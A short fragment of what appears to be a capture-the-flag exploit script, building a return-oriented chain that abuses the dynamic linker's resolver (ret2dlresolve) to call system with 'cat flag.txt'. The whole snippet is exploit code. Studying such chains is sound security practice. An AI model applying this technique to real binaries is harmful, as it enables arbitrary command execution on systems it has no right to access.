chain = [
    POP_RDI,        # 0x4011d1 : pop rdi ; ret
    dl.real_args[0],# address of "cat flag.txt"
    PLT0,           # 0x401020 : PLT resolver entry
    dl.reloc_index, # index of the fake relocation
    0,              # return address after system (clean crash)
]
